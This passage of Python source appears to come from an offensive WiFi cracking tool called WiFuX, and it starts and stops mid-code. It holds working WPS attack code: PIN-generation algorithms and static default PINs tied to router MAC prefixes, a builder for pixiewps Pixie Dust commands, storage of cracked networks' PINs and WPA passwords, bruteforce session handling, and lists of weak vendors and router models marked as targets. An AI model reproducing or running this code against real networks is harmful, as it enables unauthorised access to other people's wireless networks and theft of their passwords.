'pinMediaPack252MP252BW2': {'name': 'MediaPack 252 MP-252BW', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 38322921)}, 'pinMediaPack252MP252BW3': {'name': 'MediaPack 252 MP-252BW', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 42390480)}, 'pinAsusDSLN10': {'name': 'ASUS DSL-N10', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 77898951)}, 'pinEdimax2': {'name': 'Edimax v2', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 26713366)}, 'pinSapidoRB1602': {'name': 'Sapido RB-1602', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 79679190)}}

    @staticmethod
    def checksum(pin):
        '''Standard WPS checksum algorithm.'''

        accum = 0
        while pin:
            accum += 3 * (pin % 10)
            pin = int(pin / 10)
            accum += pin % 10
            pin = int(pin / 10)
        return (10 - accum % 10) % 10

    def generate(self, algo, mac):
        mac = NetworkAddress(mac)
        if algo not in self.algos:
            raise ValueError('Invalid WPS pin algorithm')
        pin = self.algos[algo]['gen'](mac)
        if algo == 'pinEmpty':
            return pin
        pin = pin % 10000000
        pin = str(pin) + str(self.checksum(pin))
        return pin.zfill(8)

    def getAll(self, mac, get_static=True):
        res = []
        for ID, algo in self.algos.items():
            if not algo['mode'] == self.ALGO_STATIC or get_static:
                item = {}
                item['id'] = ID
                if algo['mode'] == self.ALGO_STATIC:
                    item['name'] = 'Static PIN — ' + algo['name']
                else:
                    item['name'] = algo['name']
                item['pin'] = self.generate(ID, mac)
                res.append(item)
        return res

    def getList(self, mac, get_static=True):
        res = []
        for ID, algo in self.algos.items():
            if not algo['mode'] == self.ALGO_STATIC or get_static:
                res.append(self.generate(ID, mac))
        return res

    def getSuggested(self, mac):
        algos = self._suggest(mac)
        res = []
        for ID in algos:
            algo = self.algos[ID]
            item = {}
            item['id'] = ID
            if algo['mode'] == self.ALGO_STATIC:
                item['name'] = 'Static PIN — ' + algo['name']
            else:
                item['name'] = algo['name']
            item['pin'] = self.generate(ID, mac)
            res.append(item)
        return res

    def getSuggestedList(self, mac):
        algos = self._suggest(mac)
        res = []
        for algo in algos:
            res.append(self.generate(algo, mac))
        return res

    def getLikely(self, mac):
        res = self.getSuggestedList(mac)
        if res:
            return res[0]

    def _suggest(self, mac):
        mac = mac.replace(':', '').upper()
        algorithms = {'pin24': ('04BF6D', '0E5D4E', '107BEF', '14A9E3', '28285D', '2A285D', '32B2DC', '381766', '404A03', '4E5D4E', '5067F0', '5CF4AB', '6A285D', '8E5D4E', 'AA285D', 'B0B2DC', 'C86C87', 'CC5D4E', 'CE5D4E', 'EA285D', 'E243F6', 'EC43F6', 'EE43F6', 'F2B2DC', 'FCF528', 'FEF528', '4C9EFF', '0014D1', 'D8EB97', '1C7EE5', '84C9B2', 'FC7516', '14D64D', '9094E4', 'BCF685', 'C4A81D', '00664B', '087A4C', '14B968', '2008ED', '346BD3', '4CEDDE', '786A89', '88E3AB', 'D46E5C', 'E8CD2D', 'EC233D', 'ECCB30', 'F49FF3', '20CF30', '90E6BA', 'E0CB4E', 'D4BF7F4', 'F8C091', '001CDF', '002275', '08863B', '00B00C', '081075', 'C83A35', '0022F7', '001F1F', '00265B', '68B6CF', '788DF7', 'BC1401', '202BC1', '308730', '5C4CA9', '62233D', '623CE4', '623DFF', '6253D4', '62559C', '626BD3', '627D5E', '6296BF', '62A8E4', '62B686', '62C06F', '62C61F', '62C714', '62CBA8', '62CDBE', '62E87B', '6416F0', '6A1D67', '6A233D', '6A3DFF', '6A53D4', '6A559C', '6A6BD3', '6A96BF', '6A7D5E', '6AA8E4', '6AC06F', '6AC61F', '6AC714', '6ACBA8', '6ACDBE', '6AD15E', '6AD167', '721D67', '72233D', '723CE4', '723DFF', '7253D4', '72559C', '726BD3', '727D5E', '7296BF', '72A8E4', '72C06F', '72C61F', '72C714', '72CBA8', '72CDBE', '72D15E', '72E87B', '0026CE', '9897D1', 'E04136', 'B246FC', 'E24136', '00E020', '5CA39D', 'D86CE9', 'DC7144', '801F02', 'E47CF9', '000CF6', '00A026', 'A0F3C1', '647002', 'B0487A', 'F81A67', 'F8D111', '34BA9A', 'B4944E', '001D0F', '002682', '000C88', '001E8C', '002163', '00224D', '7054D5', 'E8B2AC', 'C4E984', 'D048F7', 'AC84C6', 'CC2D21', 'E8FC0B', '2C3033', '5C813E', '685D43'), 'pin28': ('200BC7', '4846FB', 'D46AA8', 'F84ABF', '001CDF', '001E2A', '001F3F', '00265B', '2C4401', '5C353B', '803773', '90F65290', 'E8802E', 'F0B479'), 'pin32': ('000726', 'D8FEE3', 'FC8B97', '1062EB', '1C5F2B', '48EE0C', '802689', '908D78', 'E8CC18', '2CAB25', '10BF48', '14DAE9', '3085A9', '50465D', '5404A6', 'C86000', 'F46D04', '3085A9', '801F02', '001124', '001185', '0015F9', '0016B6', '00192C', '001BFC', '001CC0', '001D8B', '001EE3', '002191', '0022A6', '0023CD', '002466', '00265A', '00900B', 'C4A81D'), 'pinDLink': ('14D64D', '1C7EE5', '28107B', '84C9B2', 'A0AB1B', 'B8A386', 'C0A0BB', 'CCB255', 'FC7516', '0014D1', 'D8EB97'), 'pinDLink1': ('0018E7', '00195B', '001CF0', '001E58', '002191', '0022B0', '002401', '00265A', '14D64D', '1C7EE5', '340804', '5CD998', '84C9B2', 'B8A386', 'C8BE19', 'C8D3A3', 'CCB255', '0014D1'), 'pinASUS': ('049226', '04D9F5', '08606E', '0862669', '107B44', '10BF48', '10C37B', '14DDA9', '1C872C', '1CB72C', '2C56DC', '2CFDA1', '305A3A', '382C4A', '38D547', '40167E', '50465D', '54A050', '6045CB', '60A44C', '704D7B', '74D02B', '7824AF', '88D7F6', '9C5C8E', 'AC220B', 'AC9E17', 'B06EBF', 'BCEE7B', 'C860007', 'D017C2', 'D850E6', 'E03F49', 'F0795978', 'F832E4', '00072624', '0008A1D3', '00177C', '001EA6', '00304FB', '00E04C0', '048D38', '081077', '081078', '081079', '083E5D', '10FEED3C', '181E78', '1C4419', '2420C7', '247F20', '2CAB25', '3085A98C', '3C1E04', '40F201', '44E9DD', '48EE0C', '5464D9', '54B80A', '587BE906', '60D1AA21', '64517E', '64D954', '6C198F', '6C7220', '6CFDB9', '78D99FD', '7C2664', '803F5DF6', '84A423', '88A6C6', '8C10D4', '8C882B00', '904D4A', '907282', '90F65290', '94FBB2', 'A01B29', 'A0F3C1E', 'A8F7E00', 'ACA213', 'B85510', 'B8EE0E', 'BC3400', 'BC9680', 'C891F9', 'D00ED90', 'D084B0', 'D8FEE3', 'E4BEED', 'E894F6F6', 'EC1A5971', 'EC4C4D', 'F42853', 'F43E61', 'F46BEF', 'F8AB05', 'FC8B97', '7062B8', '78542E', 'C0A0BB8C', 'C412F5', 'C4A81D', 'E8CC18', 'EC2280', 'F8E903F4'), 'pinAirocon': ('0007262F', '000B2B4A', '000EF4E7', '001333B', '00177C', '001AEF', '00E04BB3', '02101801', '0810734', '08107710', '1013EE0', '2CAB25C7', '788C54', '803F5DF6', '94FBB2', 'BC9680', 'F43E61', 'FC8B97'), 'pinEmpty': ('E46F13', 'EC2280', '58D56E', '1062EB', '10BEF5', '1C5F2B', '802689', 'A0AB1B', '74DADA', '9CD643', '68A0F6', '0C96BF', '20F3A3', 'ACE215', 'C8D15E', '000E8F', 'D42122', '3C9872', '788102', '7894B4', 'D460E3', 'E06066', '004A77', '2C957F', '64136C', '74A78E', '88D274', '702E22', '74B57E', '789682', '7C3953', '8C68C8', 'D476EA', '344DEA', '38D82F', '54BE53', '709F2D', '94A7B7', '981333', 'CAA366', 'D0608C'), 'pinCisco': ('001A2B', '00248C', '002618', '344DEB', '7071BC', 'E06995', 'E0CB4E', '7054F5'), 'pinBrcm1': ('ACF1DF', 'BCF685', 'C8D3A3', '988B5D', '001AA9', '14144B', 'EC6264'), 'pinBrcm2': ('14D64D', '1C7EE5', '28107B', '84C9B2', 'B8A386', 'BCF685', 'C8BE19'), 'pinBrcm3': ('14D64D', '1C7EE5', '28107B', 'B8A386', 'BCF685', 'C8BE19', '7C034C'), 'pinBrcm4': ('14D64D', '1C7EE5', '28107B', '84C9B2', 'B8A386', 'BCF685', 'C8BE19', 'C8D3A3', 'CCB255', 'FC7516', '204E7F', '4C17EB', '18622C', '7C03D8', 'D86CE9'), 'pinBrcm5': ('14D64D', '1C7EE5', '28107B', '84C9B2', 'B8A386', 'BCF685', 'C8BE19', 'C8D3A3', 'CCB255', 'FC7516', '204E7F', '4C17EB', '18622C', '7C03D8', 'D86CE9'), 'pinBrcm6': ('14D64D', '1C7EE5', '28107B', '84C9B2', 'B8A386', 'BCF685', 'C8BE19', 'C8D3A3', 'CCB255', 'FC7516', '204E7F', '4C17EB', '18622C', '7C03D8', 'D86CE9'), 'pinAirc1': ('181E78', '40F201', '44E9DD', 'D084B0'), 'pinAirc2': ('84A423', '8C10D4', '88A6C6'), 'pinDSL2740R': ('00265A', '1CBDB9', '340804', '5CD998', '84C9B2', 'FC7516'), 'pinRealtek1': ('0014D1', '000C42', '000EE8'), 'pinRealtek2': ('007263', 'E4BEED'), 'pinRealtek3': ('08C6B3',), 'pinUpvel': ('784476', 'D4BF7F0', 'F8C091'), 'pinUR814AC': ('D4BF7F60',), 'pinUR825AC': ('D4BF7F5',), 'pinOnlime': ('D4BF7F', 'F8C091', '144D67', '784476', '0014D1'), 'pinEdimax1': ('801F02', '00E04C'), 'pinEdimax2': ('801F02', '00E04C'), 'pinThomson': ('002624', '4432C8', '88F7C7', 'CC03FA'), 'pinHG532x': ('00664B', '086361', '087A4C', '0C96BF', '14B968', '2008ED', '2469A5', '346BD3', '786A89', '88E3AB', '9CC172', 'ACE215', 'D07AB5', 'CCA223', 'E8CD2D', 'F80113', 'F83DFF'), 'pinH108L': ('4C09B4', '4CAC0A', '84742A4', '9CD24B', 'B075D5', 'C864C7', 'DC028E', 'FCC897'), 'pinONO': ('5C353B', 'DC537C'), 'pinTpLink': ('F8D111', '5C353B', 'A0F3C1', '0025BC', 'F4EC38', 'F41F78', '8C1F64', '14CC20', '48EE0C', '8416F9', '306893', '3C64CF', '74FECE', 'E848B8', '1027F5'), 'pinZyxel': ('0004ED', '001349', '001AEF', '002A10', '2C6E85', '3C81D8', '404A03', '5067F0', '54AF97', '6C198F', '7478A1', 'A0F3C1', 'B082FE', 'C80E14', 'CC037B', 'E8ED05', 'F8C091', '001D0F', '405BE0'), 'pinArch': ('00227F', '001DD9', '001CDF', '001FCD', '002233', '0022B0', '00241D', '002608', '94D9B3', 'A0EC80', 'B42A0E', 'C8F653', 'D0C7C0', 'E85D4A', '442241', 'D86CE9', '00265B', 'B40F3B', 'D83214', 'CC2D21'), 'pinComtrend': ('00072B', '000E50', '001B75', '001CBB', '001D92', '002226', '002599', '00259D', '505DAA', '586ED6', '742344', 'C0C1C0', 'C864C7'), 'pin24rb': ('D8EB97', '0014D1', '3C8CF8', '001D6A', 'E0469A'), 'pin32rb': ('CCAF78', '001FE2', '001AEF'), 'pin48rb': ('5CD998', 'C8D15E', 'EC0856'), 'pinHuawei': ('00664B', '086361', '087A4C', 'E8CD2D', '30D1DC', '485929', '582C80', '882593', 'DCFE18', 'EC26CA', 'C0E018')}
        res = []
        for algo_id, masks in algorithms.items():
            if mac.startswith(masks):
                res.append(algo_id)
        return res

    def pin24(self, mac):
        return mac.integer & 16777215

    def pin28(self, mac):
        return mac.integer & 268435455

    def pin32(self, mac):
        return mac.integer % 4294967296

    def pinDLink(self, mac):
        nic = mac.integer & 16777215
        pin = nic ^ 5614165
        pin ^= ((pin & 15) << 4) + ((pin & 15) << 8) + ((pin & 15) << 12) + ((pin & 15) << 16) + ((pin & 15) << 20)
        pin %= int(10000000.0)
        if pin < int(1000000.0):
            pin += pin % 9 * int(1000000.0) + int(1000000.0)
        return pin

    def pinDLink1(self, mac):
        mac_copy = NetworkAddress(mac.integer + 1)
        return self.pinDLink(mac_copy)

    def pinASUS(self, mac):
        b = [int(i, 16) for i in mac.string.split(':')]
        pin = ''
        for i in range(7):
            pin += str((b[i % 6] + b[5]) % (10 - (i + b[1] + b[2] + b[3] + b[4] + b[5]) % 7))
        return int(pin)

    def pinAirocon(self, mac):
        b = [int(i, 16) for i in mac.string.split(':')]
        pin = (b[0] + b[1]) % 10 + (b[5] + b[0]) % 10 * 10 + (b[4] + b[5]) % 10 * 100 + (b[3] + b[4]) % 10 * 1000 + (b[2] + b[3]) % 10 * 10000 + (b[1] + b[2]) % 10 * 100000 + (b[0] + b[1]) % 10 * 1000000
        return pin

    def pin36(self, mac):
        return mac.integer % 68719476736

    def pin40(self, mac):
        return mac.integer % 1099511627776

    def pin44(self, mac):
        return mac.integer % 17592186044416

    def pin48(self, mac):
        return mac.integer

    def pin24rh(self, mac):
        '''Reverse last 3 bytes'''

        b = mac.string.split(':')
        return int(''.join(b[-1:-4:-1]), 16)

    def pin32rh(self, mac):
        '''Reverse last 4 bytes'''

        b = mac.string.split(':')
        return int(''.join(b[-1:-5:-1]), 16)

    def pin48rh(self, mac):
        '''Reverse all 6 bytes'''

        b = mac.string.split(':')
        return int(''.join(b[-1::-1]), 16)

    def pin24rn(self, mac):
        '''Reverse last 6 nibbles'''

        return int(mac.string.replace(':', '')[-1:-7:-1], 16)

    def pin32rn(self, mac):
        '''Reverse last 8 nibbles'''

        return int(mac.string.replace(':', '')[-1:-9:-1], 16)

    def pin48rn(self, mac):
        '''Reverse all 12 nibbles'''

        return int(mac.string.replace(':', '')[-1::-1], 16)

    def pin24rb(self, mac):
        '''Reverse last 24 bits'''

        return int(bin(mac.integer)[2:].zfill(24)[:-25:-1], 2)

    def pin32rb(self, mac):
        '''Reverse last 32 bits'''

        return int(bin(mac.integer)[2:].zfill(32)[:-33:-1], 2)

    def pin48rb(self, mac):
        '''Reverse all 48 bits'''

        return int(bin(mac.integer)[2:].zfill(48)[::-1], 2)

    def pinInvNIC(self, mac):
        '''Inverted NIC'''

        nic = mac.integer & 16777215
        return ~nic & 16777215

    def pinNIC2(self, mac):
        '''NIC * 2'''

        return (mac.integer & 16777215) * 2

    def pinNIC3(self, mac):
        '''NIC * 3'''

        return (mac.integer & 16777215) * 3

    def pinOUIaddNIC(self, mac):
        '''OUI + NIC'''

        s = mac.string.replace(':', '')
        oui = int(s[:6], 16)
        nic = int(s[6:], 16)
        return (oui + nic) % int(10000000.0)

    def pinOUIsubNIC(self, mac):
        '''OUI - NIC'''

        s = mac.string.replace(':', '')
        oui = int(s[:6], 16)
        nic = int(s[6:], 16)
        if nic < oui:
            return oui - nic
        return oui + 16777216 - nic & 16777215

    def pinOUIxorNIC(self, mac):
        '''OUI XOR NIC'''

        s = mac.string.replace(':', '')
        oui = int(s[:6], 16)
        nic = int(s[6:], 16)
        return oui ^ nic

    def _pinTpLink(self, mac):
        '''TP-Link default WPS PIN (last 4 bytes of MAC)'''

        return int(mac.string.replace(':', '')[4:].upper(), 16)

    def _pinZyxel(self, mac):
        '''Zyxel PIN algorithm'''

        b = [int(i, 16) for i in mac.string.split(':')]
        pin = (b[0] + b[1]) % 10
        pin += (b[2] + b[3]) % 10 * 10
        pin += (b[4] + b[5]) % 10 * 100
        pin += (b[1] + b[2]) % 10 * 1000
        pin += (b[3] + b[4]) % 10 * 10000
        pin += (b[5] + b[0]) % 10 * 100000
        pin += (b[0] + b[2]) % 10 * 1000000
        return pin

    def _pinArch(self, mac):
        '''Arcadyan/SKY/Tenda PIN algorithm'''

        b = [int(i, 16) for i in mac.string.split(':')]
        pin = (b[0] ^ b[1]) % 10
        pin += (b[1] ^ b[2]) % 10 * 10
        pin += (b[2] ^ b[3]) % 10 * 100
        pin += (b[3] ^ b[4]) % 10 * 1000
        pin += (b[4] ^ b[5]) % 10 * 10000
        pin += (b[5] ^ b[0]) % 10 * 100000
        pin += (b[0] + b[1] + b[2] + b[3] + b[4] + b[5]) % 10 * 1000000
        return pin

    def _pinComtrend(self, mac):
        '''Comtrend PIN algorithm'''

        b = [int(i, 16) for i in mac.string.split(':')]
        pin = 0
        for i in range(7):
            pin += (b[5] + b[(i + b[4] + b[5]) % 6]) % 10 * 10 ** i
        return pin

    def _pinHuawei(self, mac):
        '''Huawei INFINITUM router WPS PIN'''

        mb = [int(mac.string.replace(':', '')[i:i + 2], 16) for i in range(0, 12, 2)]
        nibbles = []
        for byte in mb:
            nibbles.append(byte >> 4 & 15)
            nibbles.append(byte & 15)
        k1 = (nibbles[0] ^ nibbles[1] ^ nibbles[2] ^ nibbles[3]) % 10
        k2 = (nibbles[4] ^ nibbles[5] ^ nibbles[6] ^ nibbles[7]) % 10
        k3 = (nibbles[8] ^ nibbles[9] ^ nibbles[10] ^ nibbles[11]) % 10
        k4 = (nibbles[0] + nibbles[1] + nibbles[2] + nibbles[3]) % 10
        k5 = (nibbles[4] + nibbles[5] + nibbles[6] + nibbles[7]) % 10
        k6 = (nibbles[8] + nibbles[9] + nibbles[10] + nibbles[11]) % 10
        return k1 * 1000000 + k2 * 100000 + k3 * 10000 + k4 * 1000 + k5 * 100 + k6 * 10


def get_hex(line):
    a = line.split(':', 3)
    return a[2].replace(' ', '').upper()

class PixiewpsData:
    def __init__(self):
        self.pke = ''
        self.pkr = ''
        self.e_hash1 = ''
        self.e_hash2 = ''
        self.authkey = ''
        self.e_nonce = ''

    def clear(self):
        self.__init__()

    def got_all(self):
        return self.pke and self.pkr and self.e_nonce and self.authkey and self.e_hash1 and self.e_hash2

    def get_pixie_cmd(self, full_range=False):
        pixiecmd = 'pixiewps --pke {} --pkr {} --e-hash1 {} --e-hash2 {} --authkey {} --e-nonce {}'.format(self.pke, self.pkr, self.e_hash1, self.e_hash2, self.authkey, self.e_nonce)
        if full_range:
            pixiecmd += ' --force'
        return pixiecmd


class ConnectionStatus:
    def __init__(self):
        self.status = ''
        self.last_m_message = 0
        self.essid = ''
        self.wpa_psk = ''
        self.bssid = ''

    def isFirstHalfValid(self):
        return self.last_m_message > 5

    def clear(self):
        self.__init__()


class StorageManager:
    def __init__(self, session_dir):
        self.session_dir = session_dir
        self.cracked_networks = {}
        self._load_all()

    def _load_all(self):
        if not os.path.exists(self.session_dir):
            return
        try:
            for fname in os.listdir(self.session_dir):
                if fname.endswith('_cracked.json'):
                    fpath = os.path.join(self.session_dir, fname)
                    try:
                        with open(fpath, 'r', encoding='utf-8') as f:
                            data = json.load(f)
                            bssid = data.get('bssid', '').upper()
                            if bssid:
                                self.cracked_networks[bssid] = data
                    except Exception:
                        continue
        except Exception:
            pass
        self._load_legacy_csv()
        self._load_legacy_txt()

    def _load_legacy_csv(self):
        csv_path = os.path.dirname(os.path.abspath(sys.argv[0])) + '/reports/stored.csv'
        if not os.path.exists(csv_path):
            return
        try:
            with open(csv_path, 'r', newline='', encoding='utf-8', errors='replace') as f:
                reader = csv.reader(f, delimiter=';', quoting=csv.QUOTE_ALL)
                next(reader)
                for row in reader:
                    if len(row) >= 5:
                        bssid = row[1].strip().upper()
                        if bssid and bssid not in self.cracked_networks:
                            self.cracked_networks[bssid] = {'bssid': bssid, 'essid': row[2].strip(), 'pin': row[3].strip(), 'psk': row[4].strip(), 'date': row[0].strip(), 'source': 'legacy_csv'}
        except Exception:
            return
        try:
            pass
        except Exception:
            return

    def _load_legacy_txt(self):
        txt_path = os.path.dirname(os.path.abspath(sys.argv[0])) + '/reports/stored.txt'
        if not os.path.exists(txt_path):
            return
        try:
            with open(txt_path, 'r', encoding='utf-8', errors='replace') as f:
                lines = f.readlines()
            entry = {}
            for line in lines:
                line = line.strip()
                if not line:
                    if 'bssid' in entry:
                        bssid = entry['bssid'].upper()
                        if bssid not in self.cracked_networks:
                            self.cracked_networks[bssid] = {'bssid': bssid, 'essid': entry.get('essid', ''), 'pin': entry.get('pin', ''), 'psk': entry.get('psk', ''), 'date': entry.get('date', ''), 'source': 'legacy_txt'}
                    entry = {}
                    continue
                if line.startswith('BSSID:'):
                    entry['bssid'] = line.split(':', 1)[1].strip()
                    continue
                if line.startswith('ESSID:'):
                    entry['essid'] = line.split(':', 1)[1].strip()
                    continue
                if line.startswith('WPS PIN:'):
                    entry['pin'] = line.split(':', 1)[1].strip().strip("'")
                    continue
                if line.startswith('WPA PSK:'):
                    entry['psk'] = line.split(':', 1)[1].strip().strip("'")
                    continue
                if not '.' in line:
                    continue
                if not ':' in line:
                    continue
                if not 'bssid' not in entry:
                    continue
                entry['date'] = line
                continue
        except Exception:
            pass

    def list_cracked_networks(self):
        print(f'{info} Cracked Networks ({len(self.cracked_networks)} total):')
        for bssid, data in self.cracked_networks.items():
            essid = data.get('essid', 'N/A')
            pin = data.get('pin', 'N/A')
            psk = data.get('psk', data.get('password', 'N/A'))
            date = data.get('date', data.get('timestamp', 'N/A'))
            src = data.get('source', 'json')
            print(f'  {cyan}{bssid}{reset} | {yellow}{essid}{reset} | PIN:{green}{pin}{reset} | PSK:{green}{psk}{reset} | {date} [{src}]')

    def is_cracked(self, bssid):
        return bssid.upper() in self.cracked_networks

    def get_cracked_info(self, bssid):
        return self.cracked_networks.get(bssid.upper())

    def save_cracked(self, bssid, essid, pin, psk):
        try:
            os.makedirs(self.session_dir, exist_ok=True)
            data = {'bssid': bssid.upper(), 'essid': essid, 'pin': pin, 'psk': psk, 'date': datetime.now().strftime('%d/%m/%y %H:%M'), 'timestamp': datetime.now().isoformat()}
            fname = bssid.replace(':', '').upper() + '_cracked.json'
            fpath = os.path.join(self.session_dir, fname)
            with open(fpath, 'w', encoding='utf-8') as f:
                json.dump(data, f, indent=2, ensure_ascii=False)
            self.cracked_networks[bssid.upper()] = data
        except Exception as e:
            print(f'{warn} StorageManager save error: {e}')
            return

    def save_bruteforce_session(self, bssid, mask):
        try:
            os.makedirs(self.session_dir, exist_ok=True)
            data = {'bssid': bssid.upper(), 'mask': mask, 'timestamp': datetime.now().isoformat()}
            fname = bssid.replace(':', '').upper() + '.run.json'
            fpath = os.path.join(self.session_dir, fname)
            with open(fpath, 'w', encoding='utf-8') as f:
                json.dump(data, f, indent=2)
        except Exception as e:
            print(f'{warn} Session save error: {e}')
            return

    def load_bruteforce_session(self, bssid):
        try:
            fname = bssid.replace(':', '').upper() + '.run.json'
            fpath = os.path.join(self.session_dir, fname)
            if os.path.exists(fpath):
                with open(fpath, 'r', encoding='utf-8') as f:
                    data = json.load(f)
                return data.get('mask')
        except Exception:
            pass

    def delete_bruteforce_session(self, bssid):
        try:
            fname = bssid.replace(':', '').upper() + '.run.json'
            fpath = os.path.join(self.session_dir, fname)
            if os.path.exists(fpath):
                os.remove(fpath)
                return
        except Exception:
            pass

    def add_to_vuln_list(self, vuln_list_file, bssid, essid, device_model=''):
        if not vuln_list_file:
            return False
        try:
            if not os.path.exists(vuln_list_file):
                with open(vuln_list_file, 'w', encoding='utf-8') as f:
                    f.write('# WiFuX Vulnerability List — auto-generated\n')
                    f.write('# Format: BSSID_prefix or model string (one per line)\n\n')
            bssid_prefix = bssid.replace(':', '').upper()[:6]
        except Exception as e:
            print(f'{warn} add_to_vuln_list error: {e}')
            return False
        try:
            with open(vuln_list_file, 'r', encoding='utf-8') as f:
                existing = f.read()
            if bssid_prefix in existing or bssid.upper() in existing:
                print(f'{iinfo} {bssid} already in vuln list — skipping')
                return True
        except Exception:
            pass
        try:
            timestamp = datetime.now().strftime('%d/%m/%y %H:%M')
            comment = f'  # {essid}'
            if device_model:
                comment += f' | {device_model}'
            comment += f' | cracked {timestamp}'
            with open(vuln_list_file, 'a', encoding='utf-8') as f:
                f.write(f'{bssid_prefix}{comment}\n')
            print(f'{ok} {cyan}Auto-added to vuln list:{reset} {yellow}{bssid_prefix}{reset} ({essid}) → {vuln_list_file}')
        except Exception as e:
            print(f'{warn} add_to_vuln_list error: {e}')
            return False
        return True

    def list_sessions(self):
        sessions = []
        if not os.path.exists(self.session_dir):
            print(f'{warn} No sessions directory found: {self.session_dir}')
            return
        for fname in sorted(os.listdir(self.session_dir)):
            if fname.endswith('.run.json'):
                fpath = os.path.join(self.session_dir, fname)
                try:
                    with open(fpath, 'r', encoding='utf-8') as f:
                        data = json.load(f)
                    sessions.append(data)
                except Exception:
                    pass
                continue
            if not fname.endswith('.session.json'):
                continue
            fpath = os.path.join(self.session_dir, fname)
            try:
                with open(fpath, 'r', encoding='utf-8') as f:
                    data = json.load(f)
                sessions.append(data)
            except Exception:
                pass
            continue
        if not sessions:
            print(f'{info} No saved bruteforce sessions found.')
            return
        print(f'\n{cyan}┌─[ WiFuX ]─•─[ Saved Sessions ]─────────────────────┐{reset}')
        print(f'{cyan}│{reset}  {'#':<3} {'BSSID':<19} {'Mask':<10} {'Attempts':<10} {'Saved at':<22}')
        print(f'{cyan}│{reset}  {'───'} {'───────────────────'} {'──────────'} {'──────────'} {'──────────────────────'}')
        for i, s in enumerate(sessions, 1):
            bssid = s.get('bssid', s.get('BSSID', 'N/A'))
            mask = s.get('mask', s.get('current_mask', s.get('current_pin_index', 'N/A')))
            attempts = s.get('attempts', s.get('statistics', {}).get('attempts', '-'))
            ts = s.get('timestamp', 'N/A')[:19].replace('T', ' ')
            print(f'{cyan}│{reset}  {str(i):<3} {yellow}{bssid:<19}{reset} {green}{str(mask):<10}{reset} {str(attempts):<10} {ts}')
            continue
        print(f'{cyan}└─[ Stay With GSMXTEAM ]──────────────────────────────────┘{reset}')
        print(f'{info} Total: {len(sessions)} session(s) in {self.session_dir}')
        print(f'{iinfo} Resume with: --resume-session <BSSID>\n')

    def get_session_for_bssid(self, bssid):
        bssid_clean = bssid.replace(':', '').upper()
        full_path = os.path.join(self.session_dir, bssid_clean + '.session.json')
        if os.path.exists(full_path):
            try:
                with open(full_path, 'r', encoding='utf-8') as f:
                    return json.load(f)
                return
            except Exception:
                pass
        run_path = os.path.join(self.session_dir, bssid_clean + '.run.json')
        if os.path.exists(run_path):
            try:
                with open(run_path, 'r', encoding='utf-8') as f:
                    return json.load(f)
            except Exception:
                return


class WeakAlgorithmDetector:
    WEAK_VENDORS = {'Realtek': ('000C42', '000EE8', '007263', '08C6B3', '00E04C', '801F02', 'E4BEED'), 'Broadcom': ('14D64D', '1C7EE5', '28107B', '84C9B2', 'B8A386', 'BCF685', 'C8BE19', 'C8D3A3', 'CCB255', 'FC7516', '204E7F', '4C17EB', '18622C', '7C03D8'), 'Atheros': ('181E78', '40F201', '44E9DD', 'D084B0', '84A423', '8C10D4', '88A6C6'), 'MediaTek': ('00264A', '1C998C', '286C07', '38D82F', '5C93A2', 'E84DD0', 'F46D04')}
    def detect(self, bssid):
        prefix = bssid.replace(':', '').upper()[:6]
        for vendor, prefixes in self.WEAK_VENDORS.items():
            if not prefix in prefixes:
                continue
            return vendor

    def check_networks(self, networks):
        for network in networks.values():
            bssid = network.get('BSSID', '')
            vendor = self.detect(bssid)
            network['weak_vendor'] = vendor
        return networks

    def report(self, networks):
        found = []
        items = networks.values() if isinstance(networks, dict) else networks
        for network in items:
            bssid = network.get('BSSID', '')
            essid = network.get('ESSID', '<Hidden>')
            vendor = self.detect(bssid)
            if vendor:
                found.append({'bssid': bssid, 'essid': essid, 'vendor': vendor})
        if not found:
            print(f'{info} No weak-algorithm vendors detected in current scan.')
            return
        print(f'\n{yellow}┌─[ WiFuX ]─•─[ Weak Algorithm Detection ]───────────┐{reset}')
        print(f'{yellow}│{reset}  {warn} {len(found)} network(s) using known-weak WPS algorithms:')
        for entry in found:
            print(f'{yellow}│{reset}  {red}→{reset} {entry['bssid']:<18} {cyan}{entry['essid']:<25}{reset} Chipset: {yellow}{entry['vendor']}{reset}')
        print(f'{yellow}├{reset}  Weak vendors: Realtek / Broadcom / Atheros / MediaTek')
        print(f'{yellow}├{reset}  These are likely {green}Pixie Dust{reset} or {green}PIN-prediction{reset} targets.')
        print(f'{yellow}└─[ Stay With GSMXTEAM ]──────────────────────────────────┘{reset}\n')


class RouterModels:
    '''Router manufacturer database — pixie dust vulnerability, default PINs, credentials (50+ vendors)'''

    VULN_CONFIRMED = {'ADSL RT2860', 'AIR3G WSC Wireless Access Point AIR3G WSC Device', 'AirLive Wireless Gigabit AP AirLive Wireless Gigabit AP', 'Archer A2', 'Archer A2 5.0', 'Archer A5', 'Archer A5 4.0', 'Archer C2', 'Archer C2 1.0', 'Archer C2 3.0', 'Archer C20', 'Archer C20 1.0', 'Archer C20 4.0', 'Archer C20 5.0', 'Archer C5', 'Archer C5 4.0', 'Archer C50', 'Archer C50 1.0', 'Archer C50 3.0', 'Archer C50 4.0', 'Archer C50 5.0', 'Archer C50 6.0', 'Archer C6U', 'Archer C6U 1.0.0', 'Archer MR200', 'Archer MR200 1.0', 'Archer MR200 4.0', 'Archer MR200 5.0', 'Archer VR300', 'Archer VR300 1.20', 'Archer VR400', 'Archer VR400 3.0', 'Archer_A9', 'Archer_A9 1.0', 'B-LINK', 'B-LINK 123456', 'Belkin AP EV-2012-09-01', 'D-Link N Router GO-RT-N150', 'D-Link Router DIR-605L', 'D-Link Router DIR-615H1', 'D-Link Router DIR-655', 'D-Link Router DIR-809', 'DAP-1360 DAP-1360', 'DIR-819', 'DIR-819 v1.0.1', 'DIR-842 DIR-842', 'DWR-921C3 WBR-0001', 'EC120-F5', 'EC120-F5 1.0', 'EV-2009-02-06', 'Enhanced Wireless Router F6D4230-4', 'Enhanced Wireless Router F6D4230-4 v1', 'Home Internet Center KEENETIC series', 'Home Internet Center Keenetic series', 'Huawei Wireless Access Point RT2860', 'JWNR2000v2(Wireless AP) JWNR2000v2', 'Keenetic Keenetic series', 'Linksys Wireless Access Point EA7500', 'Linksys Wireless Router WRT110', 'N/A EV-2010-09-20', 'NBG-419N NBG-419N', 'NETGEAR Wireless Access Point R6220', 'NETGEAR Wireless Access Point R6260', 'Netgear AP EV-2012-08-04', 'RT-G32', 'RT-G32 1234', 